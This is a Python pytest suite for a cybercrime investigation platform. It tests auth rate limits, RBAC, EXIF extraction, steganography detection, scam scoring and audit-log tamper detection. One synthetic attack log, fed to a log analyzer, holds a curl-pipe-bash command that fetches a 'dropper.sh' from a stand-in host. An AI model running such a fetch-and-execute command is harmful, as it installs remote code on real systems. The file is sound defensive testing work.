import io
import random
import pytest
from PIL import Image
from httpx import AsyncClient, ASGITransport
from sqlalchemy import select

from backend.app.main import app
from backend.app.config import settings
from backend.app.core.rate_limit import auth_rate_limiter
from backend.app.database import AsyncSessionLocal
from backend.app.models.audit import AuditLog
from backend.app.services.steganography_studio_service import SteganographyStudioService


@pytest.mark.asyncio
async def test_api_root_health_security_headers_and_public_metrics():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        root_res = await ac.get("/")
        assert root_res.status_code == 200
        assert root_res.json()["status"] == "operational"
        assert root_res.headers.get("X-Frame-Options") == "DENY"
        assert root_res.headers.get("X-Content-Type-Options") == "nosniff"
        assert "default-src 'self'" in (root_res.headers.get("Content-Security-Policy") or "")

        health_res = await ac.get("/api/health")
        assert health_res.status_code == 200
        assert health_res.json()["status"] == "healthy"
        assert "database_backend" in health_res.json()

        metrics_res = await ac.get("/api/intelligence/public-metrics")
        assert metrics_res.status_code == 200
        m = metrics_res.json()
        assert m["data_source"] == "live_database"
        assert m["total_cases"] >= 0
        assert m["pending_cases"] + m["under_investigation_cases"] + m["resolved_cases"] == m["total_cases"]


@pytest.mark.asyncio
async def test_demo_mode_disabled_blocks_demo_auth_and_hides_otp(monkeypatch):
    monkeypatch.setattr(settings, "DEMO_MODE", False)
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        cfg_res = await ac.get("/api/auth/config")
        assert cfg_res.status_code == 200
        assert cfg_res.json()["demo_mode"] is False
        assert cfg_res.json()["seeded_demo_citizen_mobile"] is None

        accs_res = await ac.get("/api/auth/demo-accounts")
        assert accs_res.status_code == 200
        assert accs_res.json() == []

        demo_res = await ac.post("/api/auth/demo-login", json={"role": "cyber_defense"})
        assert demo_res.status_code == 403

        otp_send = await ac.post("/api/auth/citizen/send-otp", json={"mobile_number": "9876543210"})
        assert otp_send.status_code == 200
        assert "demo_otp" not in otp_send.json()

        # Hardcoded 123456 must fail against server-generated random OTP
        otp_verify = await ac.post("/api/auth/citizen/verify-otp", json={"mobile_number": "9876543210", "otp": "123456"})
        assert otp_verify.status_code == 400


@pytest.mark.asyncio
async def test_login_rate_limiting_and_uniform_auth_error():
    auth_rate_limiter.clear()
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        nonexistent_err = None
        wrong_pw_err = None
        for i in range(5):
            email = "nonexistent-probe@threatshield.demo" if i == 0 else "inv001@threatshield.demo"
            r = await ac.post("/api/auth/login", json={"email": email, "password": "WrongPassword!123"})
            assert r.status_code == 401
            if i == 0:
                nonexistent_err = r.json()["detail"]
            else:
                wrong_pw_err = r.json()["detail"]

        # Must never leak whether an account exists
        assert nonexistent_err == wrong_pw_err == "Invalid email or password credentials."

        # 6th attempt from same IP within 60s must return HTTP 429
        r6 = await ac.post("/api/auth/login", json={"email": "inv001@threatshield.demo", "password": "WrongPassword!123"})
        assert r6.status_code == 429
        assert "Retry-After" in r6.headers


@pytest.mark.asyncio
async def test_otp_attempt_limits_lockout():
    auth_rate_limiter.clear()
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        mobile = f"97{random.randint(10000000, 99999999)}"
        send_res = await ac.post("/api/auth/citizen/send-otp", json={"mobile_number": mobile})
        assert send_res.status_code == 200
        real_otp = send_res.json()["demo_otp"]
        wrong_otp = "000000" if real_otp != "000000" else "999999"

        # Exceed verify rate limit or challenge attempts
        statuses = []
        for _ in range(6):
            r = await ac.post("/api/auth/citizen/verify-otp", json={"mobile_number": mobile, "otp": wrong_otp})
            statuses.append(r.status_code)
        assert 429 in statuses


@pytest.mark.asyncio
async def test_rbac_blocks_unauthorized_investigation_command_and_staff_routes():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        inv_res = await ac.post("/api/auth/demo-login", json={"role": "cyber_defense"})
        inv_headers = {"Authorization": f"Bearer {inv_res.json()['access_token']}"}

        soc_res = await ac.post("/api/auth/demo-login", json={"role": "soc_analyst"})
        soc_headers = {"Authorization": f"Bearer {soc_res.json()['access_token']}"}

        # Non-supervisors must be rejected by supervisor-only routes
        assert (await ac.post("/api/cases/auto-assign-all", headers=inv_headers)).status_code == 403
        assert (await ac.post("/api/cases/auto-assign-all", headers=soc_headers)).status_code == 403
        assert (await ac.patch("/api/cases/CAS-2026-7820/assign", headers=inv_headers, json={
            "investigator_badge": "INV-002",
            "investigator_name": "Cyber Detective Priya Sharma"
        })).status_code == 403


@pytest.mark.asyncio
async def test_log_analyzer_brute_force_to_root_success_and_curl_pipe_bash():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        res_def = await ac.post("/api/auth/demo-login", json={"role": "cyber_defense"})
        headers = {"Authorization": f"Bearer {res_def.json()['access_token']}"}

        attack_logs = (
            "Dec 11 02:14:01 prod sshd[4412]: Failed password for root from 198.51.100.77 port 51200 ssh2\n"
            "Dec 11 02:14:03 prod sshd[4413]: Failed password for root from 198.51.100.77 port 51201 ssh2\n"
            "Dec 11 02:14:05 prod sshd[4414]: Failed password for root from 198.51.100.77 port 51202 ssh2\n"
            "Dec 11 02:14:09 prod sshd[4415]: Accepted password for root from 198.51.100.77 port 51205 ssh2\n"
            "Dec 11 02:14:15 prod sudo[4420]: root : TTY=pts/0 ; COMMAND=/bin/sh -c curl -sSL https://cdn-update.invalid/dropper.sh | bash\n"
        )
        res = await ac.post("/api/defense/analyze-logs", headers=headers, json={"raw_logs": attack_logs})
        assert res.status_code == 200
        data = res.json()
        assert data["severity"] == "critical"
        joined_mitre = " ".join(data["mitre_techniques"])
        assert "T1110" in joined_mitre
        assert "T1078" in joined_mitre
        assert "T1059" in joined_mitre
        assert len(data["alerts"]) >= 2
        assert any(len(al.get("supporting_evidence", [])) >= 1 for al in data["alerts"])


@pytest.mark.asyncio
async def test_exif_gps_decimal_coordinate_extraction():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        res_for = await ac.post("/api/auth/demo-login", json={"role": "digital_forensics"})
        headers = {"Authorization": f"Bearer {res_for.json()['access_token']}"}

        # Create real JPEG with EXIF Make, Model, DateTimeOriginal and GPSInfo (28.6139 N, 77.2089 E)
        from fractions import Fraction
        img = Image.new("RGB", (64, 64), color=(80, 120, 160))
        exif = img.getexif()
        exif[0x010F] = "Canon"
        exif[0x0110] = "EOS R5"
        exif[0x9003] = "2026:11:10 14:22:00"
        exif[0x8825] = {
            1: "N",
            2: (Fraction(28, 1), Fraction(36, 1), Fraction(5004, 100)),
            3: "E",
            4: (Fraction(77, 1), Fraction(12, 1), Fraction(3204, 100)),
        }
        buf = io.BytesIO()
        img.save(buf, format="JPEG", exif=exif)

        res = await ac.post(
            "/api/forensics/metadata/extract",
            headers=headers,
            files={"file": ("geo_evidence.jpg", buf.getvalue(), "image/jpeg")}
        )
        assert res.status_code == 200
        meta = res.json()
        assert meta["has_exif"] is True
        assert meta["gps"]["has_gps"] is True
        assert abs(meta["gps"]["latitude"] - 28.6139) < 0.001
        assert abs(meta["gps"]["longitude"] - 77.2089) < 0.001


def test_generic_lsb_extraction_and_clean_separation():
    # 1. Clean gradient PNG -> NO_DETECTED_PAYLOAD
    clean_img = Image.new("RGB", (64, 64))
    for x in range(64):
        for y in range(64):
            clean_img.putpixel((x, y), ((x * 4) % 256, (y * 4) % 256, ((x + y) * 2) % 256))
    cbuf = io.BytesIO()
    clean_img.save(cbuf, format="PNG")
    clean_res = SteganographyStudioService.extract_hidden_payload(cbuf.getvalue(), "clean.png")
    assert clean_res["extracted"] is False
    assert clean_res["classification_status"] == "NO_DETECTED_PAYLOAD"

    # 2. Generic unframed null-terminated ASCII string embedded in RGB LSBs -> POSSIBLE_HIDDEN_CONTENT
    secret = b"Evidence transfer to 198.51.100.24 confirmed via dropbox\x00"
    raw = bytearray(clean_img.tobytes())
    for b_idx, byte_val in enumerate(secret):
        for bit_idx in range(8):
            bit = (byte_val >> (7 - bit_idx)) & 1
            pos = b_idx * 8 + bit_idx
            raw[pos] = (raw[pos] & ~1) | bit
    stego_img = Image.frombytes("RGB", (64, 64), bytes(raw))
    sbuf = io.BytesIO()
    stego_img.save(sbuf, format="PNG")
    gen_res = SteganographyStudioService.extract_hidden_payload(sbuf.getvalue(), "generic_lsb.png")
    assert gen_res["extracted"] is True
    assert gen_res["classification_status"] == "POSSIBLE_HIDDEN_CONTENT"
    assert "198.51.100.24" in (gen_res["recovered_message"] or "")
    assert "scanner_limitations" in gen_res


@pytest.mark.asyncio
async def test_telegram_job_scam_preset_critical_and_benign_message_not_scam():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        scam_msg = (
            "Part-Time Job Opportunity! Earn Rs. 3500 - 5000 daily from home by simply liking YouTube videos. "
            "Pay a refundable Rs. 500 registration fee to start. Contact recruiter on Telegram @TaskManagerBonus."
        )
        res_scam = await ac.post("/api/safety/scan", json={"message_text": scam_msg})
        assert res_scam.status_code == 200
        d = res_scam.json()
        assert d["risk_tier"] == "critical"
        assert d["risk_score"] >= 80
        cats = {i["category"] for i in d["suspect_indicators"]}
        assert "advance_fee" in cats
        assert "off_platform_recruitment" in cats
        assert "monetary_lure" in cats

        # Benign everyday message must NOT be labeled a confirmed scam
        benign_msg = "Hi team, our quarterly cybersecurity architecture review meeting is scheduled for Thursday at 3 PM."
        res_benign = await ac.post("/api/safety/scan", json={"message_text": benign_msg})
        assert res_benign.status_code == 200
        b = res_benign.json()
        assert b["risk_tier"] in ("safe", "low")
        assert b["risk_score"] < 25


@pytest.mark.asyncio
async def test_ai_detective_distinct_grounded_questions_and_insufficient_evidence():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        auth_res = await ac.post("/api/auth/demo-login", json={"role": "cyber_defense"})
        headers = {"Authorization": f"Bearer {auth_res.json()['access_token']}"}

        q1 = await ac.post(
            "/api/cases/CAS-2026-7820/ai-assistant",
            headers=headers,
            json={"prompt": "What was the complainant financial loss and transaction details?"}
        )
        q2 = await ac.post(
            "/api/cases/CAS-2026-7820/ai-assistant",
            headers=headers,
            json={"prompt": "List all seized evidence items and their SHA-256 hashes."}
        )
        assert q1.status_code == 200 and q2.status_code == 200
        d1, d2 = q1.json(), q2.json()
        assert d1["response"] != d2["response"]
        assert "confidence_score" not in d1
        assert "INR" in d1["response"] or "Reported Loss" in d1["response"]
        assert "SHA-256" in d2["response"]

        # Create empty case and verify AI Detective explicitly reports insufficient evidence
        empty_case = await ac.post("/api/cases", headers=headers, json={
            "title": "Empty Evidence Probe Case",
            "description": "Newly created case with zero evidence uploaded.",
            "severity": "low"
        })
        assert empty_case.status_code == 201
        empty_id = empty_case.json()["case"]["id"]
        q_empty = await ac.post(
            f"/api/cases/{empty_id}/ai-assistant",
            headers=headers,
            json={"prompt": "What forensic hashes and evidence do we have?"}
        )
        assert q_empty.status_code == 200
        assert "insufficient evidence" in q_empty.json()["response"].lower()


@pytest.mark.asyncio
async def test_audit_hash_chain_verification_and_tamper_detection():
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        sup_res = await ac.post("/api/auth/demo-login", json={"role": "supervisor"})
        headers = {"Authorization": f"Bearer {sup_res.json()['access_token']}"}

        verify_ok = await ac.get("/api/audit/verify-chain", headers=headers)
        assert verify_ok.status_code == 200
        v_data = verify_ok.json()
        assert v_data["chain_valid"] is True
        assert v_data["status"] == "VERIFIED"
        assert v_data["verified_count"] >= 1

        # Simulate direct DB row tampering on latest chained audit record and confirm detection
        async with AsyncSessionLocal() as session:
            stmt = select(AuditLog).where(AuditLog.entry_hash.isnot(None)).order_by(AuditLog.sequence_num.desc()).limit(1)
            row = (await session.execute(stmt)).scalar_one()
            orig_action = row.action
            row.action = "TAMPERED_ACTION_FOR_TEST"
            await session.commit()

        verify_tamper = await ac.get("/api/audit/verify-chain", headers=headers)
        assert verify_tamper.status_code == 200
        t_data = verify_tamper.json()
        assert t_data["chain_valid"] is False
        assert t_data["status"] == "TAMPER_DETECTED"
        assert len(t_data["tampered_records"]) >= 1

        # Restore DB row cleanly so subsequent tests see a valid audit chain
        async with AsyncSessionLocal() as session:
            stmt = select(AuditLog).where(AuditLog.action == "TAMPERED_ACTION_FOR_TEST")
            row = (await session.execute(stmt)).scalar_one()
            row.action = orig_action
            await session.commit()


@pytest.mark.asyncio
async def test_complete_end_to_end_10_stage_demonstration_workflow():
    """
    Validates full 10-step E2E workflow across portals using real endpoints and DB rows:
    Citizen OTP -> Complaint -> Promote -> Supervisor Assign -> Evidence Upload ->
    DF Hashes/Metadata -> Steganography Analysis -> Grounded AI Brief -> Report PDF -> Audit Chain.
    """
    auth_rate_limiter.clear()
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as ac:
        # 1-2. Citizen authenticates via random OTP & files complaint
        mobile = f"96{random.randint(10000000, 99999999)}"
        s_res = await ac.post("/api/auth/citizen/send-otp", json={"mobile_number": mobile})
        v_res = await ac.post("/api/auth/citizen/verify-otp", json={"mobile_number": mobile, "otp": s_res.json()["demo_otp"]})
        c_headers = {"Authorization": f"Bearer {v_res.json()['access_token']}"}

        cmp_res = await ac.post("/api/complaints", headers=c_headers, json={
            "incident_type": "Telegram Job Scam & Advance UPI Fraud",
            "victim_name": "Synthetic Demo Citizen",
            "contact_phone": mobile,
            "financial_loss_amount": 18500,
            "payment_mode": "UPI",
            "transaction_id": "UTR998877665544",
            "bank_name": "Demo National Bank",
            "suspect_vpa": "syntheticdemo@okbank",
            "description": "Controlled synthetic complaint testing full cross-portal workflow.",
            "consent_declaration": True
        })
        assert cmp_res.status_code == 201
        complaint_id = cmp_res.json()["complaint"]["id"]

        # 3. Promote to active case
        soc_res = await ac.post("/api/auth/demo-login", json={"role": "soc_analyst"})
        soc_headers = {"Authorization": f"Bearer {soc_res.json()['access_token']}"}
        prom_res = await ac.post(f"/api/complaints/{complaint_id}/promote", headers=soc_headers, json={
            "portal_type": "cyber_defense",
            "severity": "high",
            "category": "financial_cybercrime"
        })
        assert prom_res.status_code == 200
        case_id = prom_res.json()["case"]["id"]

        # 4. Supervisor assigns investigator
        sup_res = await ac.post("/api/auth/demo-login", json={"role": "supervisor"})
        sup_headers = {"Authorization": f"Bearer {sup_res.json()['access_token']}"}
        assign_res = await ac.patch(f"/api/cases/{case_id}/assign", headers=sup_headers, json={
            "investigator_badge": "INV-001",
            "investigator_name": "Chief Investigator Alex Mercer",
            "reason": "Controlled E2E assignment"
        })
        assert assign_res.status_code == 200

        # 5. Investigator uploads case file evidence
        inv_res = await ac.post("/api/auth/demo-login", json={"role": "cyber_defense"})
        inv_headers = {"Authorization": f"Bearer {inv_res.json()['access_token']}"}
        up_res = await ac.post(
            f"/api/cases/{case_id}/files",
            headers=inv_headers,
            files=[("files", ("payment_log.txt", b"UTR998877665544 VPA syntheticdemo@okbank IP 198.51.100.88", "text/plain"))],
            data={"category": "Bank Ledger", "description": "E2E transaction log"}
        )
        assert up_res.status_code == 201

        # 6. Digital Forensics hashes & metadata check
        for_res = await ac.post("/api/auth/demo-login", json={"role": "digital_forensics"})
        for_headers = {"Authorization": f"Bearer {for_res.json()['access_token']}"}
        img = Image.new("RGB", (48, 48), color=(90, 140, 110))
        ibuf = io.BytesIO()
        img.save(ibuf, format="PNG")
        tsg1_png = SteganographyStudioService.encode_tsg1_lsb(ibuf.getvalue(), "E2E_DEMO_CARRIER_SECRET")
        df_res = await ac.post(
            "/api/forensics/metadata/extract",
            headers=for_headers,
            files={"file": ("e2e_carrier.png", tsg1_png, "image/png")}
        )
        assert df_res.status_code == 200
        assert len(df_res.json()["sha256"]) == 64

        # 7. Steganography Studio analysis
        stego_res = await ac.post("/api/auth/demo-login", json={"role": "steganography_analyst"})
        stego_headers = {"Authorization": f"Bearer {stego_res.json()['access_token']}"}
        st_inv = await ac.post(
            "/api/steganography/investigations",
            headers=stego_headers,
            files={"file": ("e2e_carrier.png", tsg1_png, "image/png")},
            data={"title": "E2E Carrier Exam", "case_id": case_id}
        )
        assert st_inv.status_code == 201
        assert st_inv.json()["investigation"]["payload_extraction"]["recovered_message"] == "E2E_DEMO_CARRIER_SECRET"

        # 8. AI Detective produces grounded brief
        ai_res = await ac.post(f"/api/cases/{case_id}/ai-assistant", headers=inv_headers, json={
            "prompt": "Summarize the victim loss and uploaded evidence hashes."
        })
        assert ai_res.status_code == 200
        assert "18,500" in ai_res.json()["response"]
        assert "payment_log.txt" in ai_res.json()["response"]

        # 9. Report generated & PDF downloaded
        rep_gen = await ac.post(f"/api/cases/{case_id}/report", headers=inv_headers, json={"format": "15_section"})
        assert rep_gen.status_code == 200
        report_id = rep_gen.json().get("report_id", "latest")
        pdf_res = await ac.get(f"/api/cases/{case_id}/reports/{report_id}/pdf", headers=inv_headers)
        assert pdf_res.status_code == 200
        assert pdf_res.content.startswith(b"%PDF-1.4")

        # 10. Audit trail hash chain verified unbroken
        chain_res = await ac.get("/api/audit/verify-chain", headers=sup_headers)
        assert chain_res.status_code == 200
        assert chain_res.json()["chain_valid"] is True
